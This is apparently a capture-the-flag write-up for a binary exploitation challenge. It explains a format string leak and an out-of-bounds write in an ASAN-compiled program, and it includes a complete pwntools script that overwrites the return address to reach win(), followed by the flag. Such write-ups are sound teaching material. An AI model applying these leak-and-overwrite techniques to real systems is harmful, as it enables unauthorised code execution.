## Challenge Description
>come on in and buy some stuff of this bazar! its completly safe! its built with ASAN!

> 52.59.124.14:5030 
---

### Challenge Overview

A 64-bit PIE executable compiled with ASAN/UBSAN containing:
- Format string vulnerability in `greeting()` function
- Out-of-bounds write in ledger update
- `win()` function that prints the flag

### Vulnerability Analysis

### 1. Format String Bug
The `greeting()` function reads user input into a stack buffer and calls `printf(name)` directly without a format specifier.

### 2. Out-of-Bounds Write
The ledger update allows writing at: `ledger + slot*16 + tiny` where:
- `slot <= 128`
- `tiny <= 15`
- `bytes <= 8`

This can be used to write beyond the ledger buffer.

### Key Addresses

From binary analysis:
- `win()`: `0xdbed0`
- `greeting()`: `0xdc060`
- Return address after `greeting()` call in `main`: `0xdc052`

### Exploitation Strategy

### Step 1: Leak PIE Base
Use format string to leak addresses:
- `%8$lx` - leaks address inside `greeting()` → calculate PIE base
- `%77$lx` / `%79$lx` - one contains the saved return address

Calculate: `PIE_base = leaked_greeting - 0xdc060`

### Step 2: Locate Return Address
Compare leaked values against `PIE_base + 0xdc052`:
- If match at `%77$lx` → return address at offset `0x178` from ledger (slot=23, tiny=8)
- If match at `%79$lx` → return address at offset `0x188` from ledger (slot=24, tiny=8)

### Step 3: Overwrite Return Address
Use OOB write to overwrite saved RIP with `win()` address:
- Write 8 bytes of `win_addr` at calculated offset
- When `greeting()` returns, execution jumps to `win()`

### Why ASAN Doesn't Prevent This

ASAN protects the ledger buffer with redzones, but the saved return address is in `main`'s stack frame (not poisoned). The `__interceptor_read` only validates the destination range shadows, allowing the write to succeed.

### Exploit Script

```python
#!/usr/bin/env python3
from pwn import *

context.arch = 'amd64'
context.log_level = 'info'

HOST = '52.59.124.14'
PORT = 5030

def exploit():
    io = remote(HOST, PORT)
    
    # Binary offsets
    win_offset = 0xdbed0
    greeting_offset = 0xdc060
    ret_after_call = 0xdc052
    
    # Step 1: Leak PIE base and return address
    io.recvuntil(b'Name:')
    payload = b'LEAK|%8$lx|%77$lx|%79$lx|END'
    io.sendline(payload)
    
    io.recvuntil(b'LEAK|')
    leak_greeting = int(io.recvuntil(b'|', drop=True).decode(), 16)
    leak_77 = int(io.recvuntil(b'|', drop=True).decode(), 16)
    leak_79 = int(io.recvuntil(b'|', drop=True).decode(), 16)
    io.recvuntil(b'END')
    
    # Calculate addresses
    pie_base = leak_greeting - greeting_offset
    win_addr = pie_base + win_offset
    expected_ret = pie_base + ret_after_call
    
    log.info(f'PIE base: 0x{pie_base:x}')
    log.info(f'Win address: 0x{win_addr:x}')
    
    # Determine return address location
    if leak_77 == expected_ret:
        slot, tiny = 23, 8  # offset 0x178
        log.info('Return address at offset 0x178')
    elif leak_79 == expected_ret:
        slot, tiny = 24, 8  # offset 0x188
        log.info('Return address at offset 0x188')
    else:
        log.error('Could not find return address!')
        return None
    
    # Step 2: Overwrite return address with win()
    io.recvuntil(b'(slot index 0..128):')
    io.sendline(str(slot).encode())
    
    io.recvuntil(b'(0..15):')
    io.sendline(str(tiny).encode())
    
    io.recvuntil(b'(max 8):')
    io.sendline(b'8')
    
    io.recvuntil(b'Ink (raw bytes):')
    io.send(p64(win_addr))
    
    # Get flag
    output = io.recvall(timeout=3).decode()
    if 'ENO{' in output:
        flag = output[output.index('ENO{'):output.index('}', output.index('ENO{'))+1]
        log.success(f'FLAG: {flag}')
        return flag
    
    return None

if __name__ == '__main__':
    flag = exploit()
    if flag:
        print(f'\\n[+] FLAG: {flag}')
```

>`ENO{COMPILING_WITH_ASAN_DOESNT_ALWAYS_MEAN_ITS_SAFE!!!}`